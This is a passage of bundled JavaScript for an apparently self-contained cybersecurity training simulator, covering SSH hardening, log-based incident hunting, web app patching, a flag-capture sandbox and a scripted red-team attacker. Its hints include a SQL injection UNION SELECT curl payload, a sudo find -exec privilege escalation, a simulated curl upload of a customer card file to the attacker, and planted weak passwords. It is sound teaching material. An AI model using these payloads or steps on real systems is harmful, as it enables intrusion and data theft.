        services: [{ name: "ssh", root: "yes", passwords: "yes" }, { name: "nginx" }],
        files: { "/root/REWARD.txt": { c: `When ssh is key-only, root login is off, and ufw allows only 22 and 443, this flag is yours: ${flag}
`, owner: "root", mode: 384 } }
      });
      return { entry: { host: "soc", user: "analyst" }, autorun: "ssh ops@web01" };
    },
    steps: [
      { do: "Log into web01 as ops from your console. Read the current SSH settings.", hint: "ssh ops@web01, then: sudo cat /etc/ssh/sshd_config", check: (p) => p.onHost("web01", /sshd_config/) },
      { do: "Turn off root login over SSH (set PermitRootLogin to no).", hint: `sudo sed -i 's/^PermitRootLogin yes/PermitRootLogin no/' /etc/ssh/sshd_config`, check: (p) => p.conf("web01", "permitrootlogin") === "no" },
      { do: "Require SSH keys: turn PasswordAuthentication off.", hint: `sudo sed -i 's/^PasswordAuthentication yes/PasswordAuthentication no/' /etc/ssh/sshd_config`, check: (p) => p.conf("web01", "passwordauthentication") === "no" },
      { do: "Restart SSH so the changes take effect.", hint: "sudo systemctl restart ssh", check: (p) => p.onHost("web01", /systemctl restart ssh|service ssh restart/) },
      { do: "Set the firewall to deny incoming by default, then allow only 22 and 443, and enable it.", hint: "sudo ufw default deny incoming; sudo ufw allow 22; sudo ufw allow 443; sudo ufw enable", check: (p) => {
        const h2 = p.host("web01");
        return h2?.fw.on && h2.fw.def === "deny" && h2.fw.rules.some((r) => r.port === "22" && r.act === "allow") && h2.fw.rules.some((r) => r.port === "443" && r.act === "allow");
      } },
      { do: "The host writes the flag once it is hardened. Read /root/REWARD.txt and submit it.", hint: "sudo cat /root/REWARD.txt", check: (p) => p.flags.size > 0 }
    ],
    verify(w) {
      const h2 = w.hosts.web01;
      if (h2?.fw.on && h2.fw.def === "deny" && h2.sshConf?.permitrootlogin === "no" && h2.sshConf?.passwordauthentication === "no" && h2.fw.rules.some((r) => r.port === "22") && h2.fw.rules.some((r) => r.port === "443")) {
        if (!h2.fs.get("/root/REWARD.txt").unlocked) h2.fs.get("/root/REWARD.txt").unlocked = true;
      }
    }
  });
  add({
    id: "def-hunt",
    track: "Defense",
    level: 3,
    time: 18,
    title: "Hunt an attacker in the logs",
    brief: `An alert says something is off on the web server. You have the full logs in your **SOC console** and a search language to sift them.

You will find the attacker's IP by their failed logins, confirm they eventually got in, see what they did, and write the firewall rule that blocks them. The search box uses filters like \`source:auth\`, \`type:ssh_fail\`, \`ip:1.2.3.4\`, and \`| count by ip > 5 in 60s\`.`,
    build(w) {
      const flag = this._flag = flagFor("hunt");
      const bad = "203.0.113.66";
      soc(w);
      const h2 = w.addHost({ name: "web01", ips: ["10.10.10.20", "10.10.20.20"], dns: ["shop.tayri.lab"], users: { ...opsUser, deploy: { pass: "dragon2025", groups: ["sudo"] } }, sudoers: opsSudo, services: [{ name: "ssh" }, { name: "nginx" }] });
      detectors(w);
      customers(w);
      const base = Date.now() - 36e5;
      const good = ["198.51.100.14", "198.51.100.27"];
      for (let i = 0; i < 30; i++) w.log(h2, "auth", `sshd[${2e3 + i}]: Failed password for deploy from ${bad} port ${3e4 + i} ssh2`, { ip: bad, user: "deploy", type: "ssh_fail", sev: "low", t: base + i * 1500 });
      for (const g of good) w.log(h2, "auth", `sshd[9${rand(100, 999)}]: Accepted password for nora from ${g} port 40022 ssh2`, { ip: g, user: "nora", type: "ssh_ok", t: base + 5e4 });
      w.log(h2, "auth", `sshd[9977]: Accepted password for deploy from ${bad} port 48122 ssh2`, { ip: bad, user: "deploy", type: "ssh_ok", sev: "crit", t: base + 6e4 });
      w.log(h2, "proc", `audit: uid change 1000 -> 0 exe=/bin/bash`, { type: "privesc", sev: "high", user: "deploy", t: base + 9e4 });
      w.log(h2, "auth", `useradd[4410]: new user: name=support, uid=0`, { ip: bad, user: "support", type: "useradd", sev: "high", t: base + 95e3 });
      this._bad = bad;
      this._flag2 = `FLAG{the-ip-is-${bad}}`;
      h2.fs.put("/root/incident-reward.txt", `If you banned ${bad}, here is your flag: ${flag}
`, { owner: "root", mode: 384 });
      return { entry: { host: "soc", user: "analyst" }, siem: true };
    },
    steps: [
      { do: "In the Log Search panel, find the failed SSH logins. Which single IP is responsible for a flood of them? Search: type:ssh_fail | count by ip > 5 in 60s", hint: "Open the Log Search window from the bar. The count query groups by IP and shows which one crosses the threshold.", check: (p) => p.marks.foundBadIp },
      { do: "Confirm that same IP eventually logged in successfully. Search: type:ssh_ok ip:203.0.113.66", hint: "A successful login from the same address that was guessing is a breach.", check: (p) => p.marks.foundBreach },
      { do: "See what they did after: search for privesc and for a new user being created (type:privesc  and  type:useradd).", hint: "They became root and added a hidden account called support.", check: (p) => p.marks.foundPost },
      { do: "Log into web01 as ops and block the attacker IP at the firewall.", hint: "ssh ops@web01, then: sudo ufw deny from 203.0.113.66 ; sudo ufw enable", check: (p) => p.banned("web01", "203.0.113.66") || p.host("web01")?.fw.rules.some((r) => r.from.includes("203.0.113.66") && r.act === "deny") },
      { do: "Read /root/incident-reward.txt on web01 and submit the flag.", hint: "sudo cat /root/incident-reward.txt", check: (p) => p.flags.size > 0 }
    ]
  });
  add({
    id: "def-webfix",
    track: "Defense",
    level: 4,
    time: 18,
    title: "Close the holes in a web app",
    brief: `You met the Tayri Gear shop from the attacker's side. Now you fix it. The app reads its weaknesses from \`/etc/shop/shop.conf\`, and restarting nginx applies the change.

You will turn off the unsafe query builder (stopping SQL injection), make it escape HTML (stopping stored XSS), check invoice ownership (stopping the data leak), and remove the risky ping tool. A re-check runs the same attacks and must fail.

Log in to fix it with: **ssh ops@shop.tayri.lab** (password **TayriOps-2026**).`,
    build(w) {
      const flag = this._flag = flagFor("patched");
      attacker(w);
      const h2 = shopHost(w, {
        conf: {},
        site: { users: [{ name: "admin", pass: strong(), role: "admin" }], secret: `patched build: ${flag}` },
        users: { ...opsUser, ops: { ...opsUser.ops, pass: "TayriOps-2026" } },
        sudoers: opsSudo
      });
      h2.fs.put("/root/patched-flag.txt", `Once SQL injection, stored XSS and the invoice leak are all closed, submit: ${flag}
`, { owner: "root", mode: 384 });
      this._host = h2;
      return { entry: { host: "tayri", user: "learner" }, note: "You have both your attacker machine and ops access (ssh ops@shop.tayri.lab) to fix it." };
    },
    steps: [
      { do: "First, prove the hole is real: dump the users table with UNION SELECT through the products page.", hint: `curl -s "http://shop.tayri.lab/products?category=x' UNION SELECT name,password,role FROM users -- -"`, check: (p) => p.out(/[a-f0-9]{32}|admin/, /UNION SELECT/i) },
      { do: "Log into the shop host as ops and open /etc/shop/shop.conf.", hint: "ssh ops@shop.tayri.lab, then sudo cat /etc/shop/shop.conf", check: (p) => p.onHost("web01", /shop\.conf/) },
      { do: "Turn off the unsafe query builder: set unsafe_sql to no. Then set escape_html to yes and check_invoice_owner to yes, and ping_tool to off.", hint: `Use sed, e.g. sudo sed -i 's/unsafe_sql = yes/unsafe_sql = no/' /etc/shop/shop.conf  (repeat for the others), or edit with: sudo nano /etc/shop/shop.conf`, check: (p) => {
        const c3 = p.host("web01")?.parseConf("/etc/shop/shop.conf") || {};
        return c3.unsafe_sql === "no" && c3.escape_html === "yes" && c3.check_invoice_owner === "yes";
      } },
      { do: "Restart nginx so the new settings load.", hint: "sudo systemctl restart nginx", check: (p) => p.onHost("web01", /systemctl restart nginx|service nginx restart/) },
      { do: "Run the same UNION SELECT attack again from your attacker machine. It must no longer dump data.", hint: `The earlier curl should now return normal rows or nothing, not the users table.`, check: (p) => {
        const h2 = p.host("web01");
        return h2?.site && !h2.site.vuln.sqli;
      } },
      { do: "Read /root/patched-flag.txt and submit the flag.", hint: "sudo cat /root/patched-flag.txt", check: (p) => p.flags.size > 0 }
    ]
  });
  MISSIONS.forEach((m2) => {
    const b = m2.build.bind(m2);
    m2.build = (w) => {
      const r = b(w);
      w._mission = m2;
      return r;
    };
    m2.steps.forEach((s2) => {
      const c3 = s2.check;
      s2.check = (p) => {
        p._mission = m2;
        return c3.call(m2, p);
      };
    });
  });
  var TRACKS = ["Foundations", "Attack", "Defense"];
  var byId2 = (id) => MISSIONS.find((m2) => m2.id === id);

  // src/ui/browser.js
  function BrowserApp(done, onPick) {
    const node = h("div", { class: "browser" });
    const dots = (lv) => h("span", { class: "d" }, ...Array.from({ length: 5 }, (_, i) => h("i", { class: i < lv ? "on" : "" })));
    TRACKS.forEach((track) => {
      const ms = MISSIONS.filter((m2) => m2.track === track);
      if (!ms.length) return;
      node.append(h("h3", {}, track));
      const cards = h("div", { class: "cards" });
      ms.forEach((m2) => cards.append(h(
        "div",
        { class: "card" + (done.has(m2.id) ? " done" : ""), onclick: () => onPick(m2) },
        h("span", { class: "lv" }, `L${m2.level}`),
        h("h4", {}, m2.title),
        h("p", {}, m2.brief.replace(/[*`#]/g, "").split("\n")[0]),
        h("div", { class: "meta" }, dots(m2.level), h("span", {}, `~${m2.time} min`), h("span", {}, `${m2.steps.length} steps`))
      )));
      node.append(cards);
    });
    return { icon: ICON.book, title: "Missions", sub: `${done.size}/${MISSIONS.length} done`, node };
  }

  // src/missions/sandbox.js
  function buildSandbox() {
    const w = newWorld({ speed: 1 });
    const you = attacker(w);
    const flags = {};
    const F = (k) => flags[k] = mkFlag();
    const shop = shopHost(w, {
      name: "web01",
      ips: ["10.10.10.20"],
      dns: ["shop.tayri.lab"],
      users: { deploy: { pass: "dragon2025", groups: ["sudo"], gecos: "Deploy" } },
      sudoers: ["deploy ALL=(ALL) NOPASSWD: /usr/bin/find"],
      site: { users: [{ name: "admin", pass: "autumn2025", role: "admin" }, { name: "nora", pass: "sunshine1", role: "customer" }], secret: `web admin area: ${F("web-admin")}`, backup: `internal: the deploy ssh password is dragon2025
${F("web-backup")}
`, invoiceFlag: F("web-invoice") },
      conf: {},
      files: { "/home/deploy/user.txt": { c: `${F("web-user")}
`, owner: "deploy" }, "/root/root.txt": { c: `${F("web-root")}
`, owner: "root", mode: 384 } }
    });
    const files = w.addHost({
      name: "files01",
      ips: ["10.10.10.30"],
      dns: ["files.tayri.lab"],
      role: "File server",
      users: { mira: { pass: pick(["password1", "qwerty123", "welcome2025"]), groups: ["sudo"] } },
      services: [{ name: "ssh" }],
      sudoers: ["mira ALL=(ALL) NOPASSWD: ALL"],
      files: { "/srv/share/passwords.old": { c: `old accounts
admin:autumn2025
backup-svc:${pick(["monkey123", "letmein2024"])}
`, mode: 420, owner: "mira" }, "/home/mira/notes.txt": { c: `${F("files-user")}
TODO: stop leaving passwords.old world-readable in /srv/share
`, owner: "mira" }, "/root/root.txt": { c: `${F("files-root")}
`, owner: "root", mode: 384 } }
    });
    const db = w.addHost({
      name: "db01",
      ips: ["10.10.10.40"],
      role: "Database",
      services: [{ name: "ssh" }, { name: "mysql", port: 3306, product: "MySQL", version: "8.0.35", bind: "0.0.0.0" }],
      users: { dba: { pass: strong() } },
      files: { "/root/flag.txt": { c: `${F("db-root")}
`, owner: "root", mode: 384 } }
    });
    w.zone = { "tayri.lab": [["NS", "ns1.tayri.lab"], ["MX", "mail.tayri.lab"], ["TXT", "tayri-verify=do-not-scan-outside-lab"]], "shop.tayri.lab": [["A", "10.10.10.20"]], "files.tayri.lab": [["A", "10.10.10.30"]], "secret.tayri.lab": [["A", "10.10.10.40"]] };
    w.axfr = true;
    w.whois = { "tayri.lab": "Domain: tayri.lab\nRegistrant: Tayri Gear (simulated)\nName Server: ns1.tayri.lab\nNote: this is a self-contained training domain" };
    detectors(w);
    customers(w);
    const allFlags = Object.values(flags);
    w.scoreTargets = [
      { host: "web01", name: "Web: admin area (SQL injection)", flag: flags["web-admin"] },
      { host: "web01", name: "Web: hidden backup", flag: flags["web-backup"] },
      { host: "web01", name: "Web: invoice leak (IDOR)", flag: flags["web-invoice"] },
      { host: "web01", name: "Web: deploy user shell", flag: flags["web-user"] },
      { host: "web01", name: "Web: root on web01", flag: flags["web-root"] },
      { host: "files01", name: "Files: mira login", flag: flags["files-user"] },
      { host: "files01", name: "Files: root on files01", flag: flags["files-root"] },
      { host: "db01", name: "DB: root on db01", flag: flags["db-root"] }
    ];
    return { w, entry: { host: "tayri", user: "learner" }, flags: allFlags, targets: w.scoreTargets };
  }

  // src/missions/live.js
  function buildLive({ speed = 1 } = {}) {
    const w = newWorld({ speed });
    const con = soc(w);
    const web = shopHost(w, {
      name: "web01",
      ips: ["10.10.10.20", "10.10.20.20"],
      dns: ["shop.tayri.lab"],
      users: { ...opsUser, deploy: { pass: "dragon2025", groups: ["sudo"], gecos: "Deploy" } },
      sudoers: [...opsSudo, "deploy ALL=(ALL) NOPASSWD: /usr/bin/find"],
      site: { users: [{ name: "admin", pass: "autumn2025", role: "admin" }], secret: "admin" },
      conf: {},
      files: { "/srv/customers.csv": { c: "name,email,card\nnora,nora@mail.lab,4410\nsam,sam@mail.lab,9034\n", owner: "root", mode: 416 } }
    });
    detectors(w);
    customers(w);
    void con;
    return { w, web, entry: { host: "soc", user: "analyst" } };
  }
  var STAGES = [
    { key: "recon", say: "An outside host is scanning the network.", weight: 0 },
    { key: "brute", say: 'They are guessing SSH passwords for "deploy".', weight: 1 },
    { key: "login", say: "They guessed the password and logged in as deploy.", weight: 2 },
    { key: "privesc", say: "They used a sudo mistake to become root.", weight: 3 },
    { key: "persist", say: 'They created a hidden account called "support".', weight: 3 },
    { key: "exfil", say: "They are copying the customer card file off the host.", weight: 4 }
  ];
  var RedTeam = class {
    constructor(w, web, { onNarrate, onEnd, pace = 1 } = {}) {
      this.w = w;
      this.web = web;
      this.ip = "203.0.113.66";
      this.stage = 0;
      this.onNarrate = onNarrate || (() => {
      });
      this.onEnd = onEnd || (() => {
      });
      this.pace = pace;
      this.alive = true;
      this.ipChanges = 0;
      this.objective = false;
      this.rooted = false;
      this.narrated = {};
      this.stall = 0;
    }
    blockedAtNetwork() {
      return this.web.fw.bans.has(this.ip) || this.web.fw.on && this.web.fw.rules.some((r) => r.from.includes(this.ip) && (r.act === "deny" || r.act === "reject"));
    }
    sshGuessable() {
      return this.web.sshConf?.passwordauthentication !== "no" && !!this.web.users.deploy && !this.web.users.deploy.locked;
    }
    start() {
      this.loop();
      this.onNarrate({ sev: "info", text: "Red team engaged. Watch the alerts and log search. Stop them before they reach the customer data." });
    }
    stop() {
      this.alive = false;
    }
    narrate(s2, text) {
      if (this.narrated[s2]) return;
      this.narrated[s2] = 1;
      this.onNarrate({ sev: STAGES.find((x) => x.key === s2)?.weight >= 3 ? "high" : "med", text });
    }
    async loop() {
      const step = () => 2600 / this.pace + rand(0, 900);
      try {
        while (this.alive && !this.objective) {
          await this.w.sleep(step());
          if (!this.alive) return;
          if (this.w.paused) continue;
          await this.tick();
        }
      } catch (e) {
        if (e?.name !== "AbortError") console.error(e);
      }
    }
    async tick() {
      const web = this.web, w = this.w;
      if (web.isolated) {
        if (this.rooted) {
          this.narrate("iso", "The attacker lost their connection \u2014 the host is isolated.");
        }
      }
      if (this.blockedAtNetwork() && !this.rooted) {
        if (this.ipChanges < 2) {
          this.ipChanges++;
          this.ip = `203.0.113.${rand(70, 240)}`;
          this.onNarrate({ sev: "med", text: `Blocked. The attacker moved to a new address (${this.ip}) and is trying again.` });
          this.stage = Math.min(this.stage, 1);
          return;
        }
        this.alive = false;
        return this.onEnd({ win: true, reason: "The attacker was blocked at the firewall and gave up. The network held." });
      }
      const s2 = STAGES[Math.min(this.stage, STAGES.length - 1)];
      switch (s2.key) {
        case "recon": {
          w.log(web, "fw", `kernel: [UFW AUDIT] IN=eth0 SRC=${this.ip} DST=10.10.10.20 PROTO=TCP SYN probes=1000`, { ip: this.ip, type: "scan", sev: "low" });
          this.narrate("recon", s2.say);
          this.stage++;
          break;
        }
        case "brute": {
          for (let i = 0; i < 6; i++) web.sshAuth("deploy", { pass: "x" + i }, this.ip);
          this.narrate("brute", s2.say);
          if (!this.sshGuessable() || this.blockedAtNetwork()) {
            if (++this.stall > 5) {
              this.alive = false;
              return this.onEnd({ win: true, reason: this.sshGuessable() ? "The attacker could not get past the firewall and gave up." : "Password login is off, so the password guessing was useless. The attacker gave up." });
            }
            return;
          }
          this.stall = 0;
          this.stage++;
          break;
        }
        case "login": {
          if (!this.sshGuessable() || this.blockedAtNetwork()) {
            if (++this.stall > 5) {
              this.alive = false;
              return this.onEnd({ win: true, reason: "The attacker lost their way in and gave up." });
            }
            this.stage = 1;
            return;
          }
          const a = web.sshAuth("deploy", { pass: "dragon2025" }, this.ip);
          if (!a.ok) {
            this.stage = 1;
            return;
          }
          this.sessionPid = a.pid;
          this.rooted = false;
          this.narrate("login", s2.say);
          this.stage++;
          break;
        }
        case "privesc": {
          if (!web.procs.some((p) => p.pid === this.sessionPid) || web.isolated) {
            this.narrate("lost", "The attacker session was cut.");
            return this.lost();
          }
          await w.run(web, "deploy", "sudo find /tmp -maxdepth 0 -exec whoami \\;");
          w.log(web, "proc", `audit: uid change 1000 -> 0 exe=/bin/bash`, { type: "privesc", sev: "high", user: "deploy", ip: this.ip });
          w.emit("priv", { host: web.name, user: "root" });
          this.rooted = true;
          this.narrate("privesc", s2.say);
          this.stage++;
          break;
        }
        case "persist": {
          if (web.isolated) return this.lost();
          web.addUser("support", { uid: 0 });
          w.log(web, "auth", `useradd[${rand(4e3, 4999)}]: new user: name=support, uid=0`, { ip: this.ip, user: "support", type: "useradd", sev: "high" });
          w.emit("user", { host: web.name, user: "support" });
          this.narrate("persist", s2.say);
          this.stage++;
          break;
        }
        case "exfil": {
          if (web.isolated) return this.lost();
          w.log(web, "proc", `audit: EXECVE uid=0 a0="curl" a1="-T" a2="/srv/customers.csv" dest=${this.ip}:443`, { type: "exfil", sev: "crit", user: "root", ip: this.ip });
          w.emit("exfil", { host: web.name, file: "/srv/customers.csv" });
          this.objective = true;
          this.alive = false;
          return this.onEnd({ win: false, reason: "The attacker copied the customer card file off the host. Objective reached \u2014 they win this round." });
        }
      }
    }
    lost() {
      if (this.rooted && !this.web.procs.some((p) => p.pid === this.sessionPid)) {
        this.stage = Math.max(this.stage, 2);
        this.rooted = false;
      }
    }
  };

  // src/ui/app.js
  var DONE = new Set(JSON.parse(localStorage.getItem("ch-done") || "[]"));
  var saveDone = () => localStorage.setItem("ch-done", JSON.stringify([...DONE]));
  var wm;
  var session;
  var redteam;
  var liveTray;
  function clearAll() {
    if (redteam) {
      redteam.stop();
      redteam = null;
    }
    if (session) {
      session.dispose();
      session = null;
    }
    liveTray = null;
    wm.setTray([]);
    wm.wss = Array.from({ length: 5 }, () => []);
    wm.cur = 0;
    wm.focus = null;
    wm.layout();
  }
  function newTerm(ws = wm.cur) {
    if (!session) return;
    return wm.open(TermApp(session, session.entry, wm), { ws, tag: "term" });
  }
  function openMissions() {
    const app = BrowserApp(DONE, (m2) => startMission(m2));
    wm.open(app, { tag: "missions" });
  }
  function startMission(m2) {
    clearAll();
    const w = newWorld({ speed: 1 });
    const r = m2.build(w);
    session = new Session({ w, mission: m2, entry: r.entry, kind: "mission" });
    session.onWin = () => {
      DONE.add(m2.id);
      saveDone();
      wm.toast(`<b>Mission complete:</b> ${m2.title}. Well done.`, "good");
    };
    wm.open(LessonApp(session, wm), { ws: 0, tag: m2.track.toLowerCase() });
    const term = newTerm(0);
    if (r.siem || m2.track === "Defense") {
      wm.open(LogApp(session, wm), { ws: 1, tag: "logs" });
      wm.open(AlertApp(session, wm), { ws: 1, tag: "alerts" });
    }
    wm.open(MapApp(session, wm), { ws: 2, tag: "map" });
    if (m2.id === "def-hunt") {
      session.onLogQuery = (q, res) => {
        const p = session.progress;
        if (/type:ssh_fail/.test(q) && res.alerts?.length) p.marks.foundBadIp = true;
        if (/type:ssh_ok/.test(q) && res.hits.some((e) => e.ip === "203.0.113.66")) p.marks.foundBreach = true;
        if (/type:privesc/.test(q) && res.hits.length) p.marks._priv = true;
        if (/type:useradd/.test(q) && res.hits.length) p.marks._user = true;
        p.marks.foundPost = p.marks._priv && p.marks._user;
        session.onCheck?.();
      };
    }
    if (m2.verify) session._verifyTimer = setInterval(() => {
      m2.verify(w);
      session.onCheck?.();
    }, 1200);
    const oldDispose = session.dispose.bind(session);
    session.dispose = () => {
      clearInterval(session._verifyTimer);
      oldDispose();
    };
    wm.goWs(0);
    if (r.autorun && term) setTimeout(() => term.term.runCanned(r.autorun, r.autoAnswers), 350);
    wm.toast(`Started: <b>${m2.title}</b>`, "");
  }
  function startSandbox() {
    clearAll();
    const sb = buildSandbox();
    session = new Session({ w: sb.w, entry: sb.entry, targets: sb.targets, flags: sb.flags, kind: "sandbox" });
    session.onFlag = (v, ok) => {
      if (ok) wm.toast(`<b>Flag captured</b> \u2014 ${session.flagsFound.size}/${session.targets.length}`, "good");
      if (session.flagsFound.size === session.targets.length) wm.toast("<b>All flags captured \u2014 TAyriBox cleared!</b>", "good");
    };
    newTerm(0);
    wm.open(MapApp(session, wm), { ws: 0, tag: "map" });
    wm.open(ScoreApp(session, wm), { ws: 1, tag: "flags" });
    wm.open(HelpApp(), { ws: 1 });
    wm.goWs(0);
    wm.toast("<b>TAyriBox free-play</b> \u2014 4 machines, 8 flags. Start with: nmap -sn 10.10.10.0/24", "");
  }
  function startLive() {
    clearAll();
    const L = buildLive({ speed: 1 });
    session = new Session({ w: L.w, entry: L.entry, kind: "live", targets: [] });
    const scoreState = { ended: false };
    redteam = new RedTeam(L.w, L.web, {
      pace: 1,
      onNarrate: ({ sev, text }) => wm.toast(text, sev === "high" ? "bad" : sev === "med" ? "warn" : ""),
      onEnd: ({ win, reason }) => {
        scoreState.ended = true;
        endLive(win, reason);
      }
    });
    wm.open(AlertApp(session, wm), { ws: 0, tag: "alerts" });
    wm.open(LogApp(session, wm), { ws: 0, tag: "logs" });
    newTerm(0);
    wm.open(MapApp(session, wm), { ws: 1, tag: "map" });
    liveTray = h("div", { class: "tray live" }, h("span", { class: "dot" }), h("b", {}, "RED TEAM LIVE"));
    const pauseBtn = h("button", { class: "tray", onclick: () => {
      L.w.paused = !L.w.paused;
      pauseBtn.innerHTML = L.w.paused ? "\u25B6 Resume" : "\u23F8 Pause";
    } }, "\u23F8 Pause");
    wm.setTray([liveTray, pauseBtn]);
    wm.goWs(0);
    redteam.start();
    wm.toast("<b>Live defense started.</b> You are the analyst on the SOC. Open a terminal and stop them. Try: ssh ops@web01", "warn");
    session._live = L;
  }
  function endLive(win, reason) {
    wm.setTray([h("div", { class: "tray" }, h("b", { style: { color: win ? "var(--green)" : "var(--red)" } }, win ? "\u2713 DEFENDED" : "\u2717 BREACHED"))]);
    wm.toast(`<b>${win ? "You held the line!" : "They got in."}</b> ${reason}`, win ? "good" : "bad");
  }
  function openGlossary(id) {
    const ws = wm.wss.findIndex((l) => l.some((x) => x.app.glossary));
    if (ws < 0) return wm.open(GlossaryApp(id), { tag: "glossary" });
    const win = wm.wss[ws].find((x) => x.app.glossary);
    wm.goWs(ws);
    if (id) win.app.show(id);
    wm.setFocus(win);
  }
  function registerLauncher() {
    const L = [
      { name: "Terminal", icon: ICON.term, desc: "Super+Enter", run: () => {
        if (!session) startSandbox();
        newTerm();
      } },
      { name: "Missions", icon: ICON.book, desc: "guided lessons", run: () => openMissions() },
      { name: "TAyriBox free-play", icon: ICON.target, desc: "attack the lab network", run: () => startSandbox() },
      { name: "Live defense (red vs blue)", icon: ICON.swords, desc: "realtime", run: () => startLive() },
      { name: "Log Search", icon: ICON.log, desc: "SOC", run: () => session && wm.open(LogApp(session, wm), { tag: "logs" }) },
      { name: "Alerts", icon: ICON.bell, desc: "detections", run: () => session && wm.open(AlertApp(session, wm), { tag: "alerts" }) },
      { name: "Network Map", icon: ICON.map, desc: "topology", run: () => session && wm.open(MapApp(session, wm), { tag: "map" }) },
      { name: "Flags", icon: ICON.flag, desc: "scoreboard", run: () => session && session.targets.length && wm.open(ScoreApp(session, wm), { tag: "flags" }) },
      { name: "Color theme", icon: ICON.palette, desc: "change the look", run: () => wm.themes.show() },
      { name: "Glossary", icon: ICON.glossary, desc: "F1 \xB7 terms explained", run: () => openGlossary() },
      { name: "Help", icon: ICON.help, desc: "how to use this", run: () => wm.open(HelpApp()) }
    ];
    L.forEach((i) => wm.addLaunch(i));
  }
  var BOOT = ["[ OK ] Reached target TAyriBox base system", "[ OK ] Started simulated network 10.10.10.0/24", "[ OK ] Started lab web + database services", "[ OK ] Loaded detection rules", "[ OK ] Mounted self-contained sandbox (no real network access)", "[ OK ] Started tiling desktop"];
  async function boot() {
    const logEl = el("#boot .log");
    for (const l of BOOT) {
      logEl.append(h("div", { html: l.replace("[ OK ]", '<span class="ok">[ OK ]</span>') }));
      await new Promise((r) => setTimeout(r, 230));
    }
    await new Promise((r) => setTimeout(r, 350));
    const b = el("#boot");
    b.style.opacity = "0";
    setTimeout(() => b.remove(), 500);
  }
  async function main() {
    const SQL2 = await window.initSqlJs({ locateFile: () => "sql-wasm.wasm" });
    setSQL(SQL2);
    wm = new WM(el("#root"));
    registerLauncher();
    initGlossary({ open: openGlossary });
    wm.addBarButton(h("button", { title: "Look up a term or command (F1)", onclick: () => openGlossary() }, h("span", { html: ICON.glossary }), "Glossary"));
    await boot();
    startSandbox();
    openMissions();
    wm.open(HelpApp(), { ws: wm.cur });
    wm.goWs(0);
  }
  window.addEventListener("unhandledrejection", (e) => {
    if (e.reason && e.reason.name === "AbortError") e.preventDefault();
  });
  window.addEventListener("DOMContentLoaded", main);
  window.__ch = { startMission, startSandbox, startLive, byId: byId2, openGlossary, get session() {
    return session;
  }, get wm() {
    return wm;
  }, get redteam() {
    return redteam;
  } };
})();
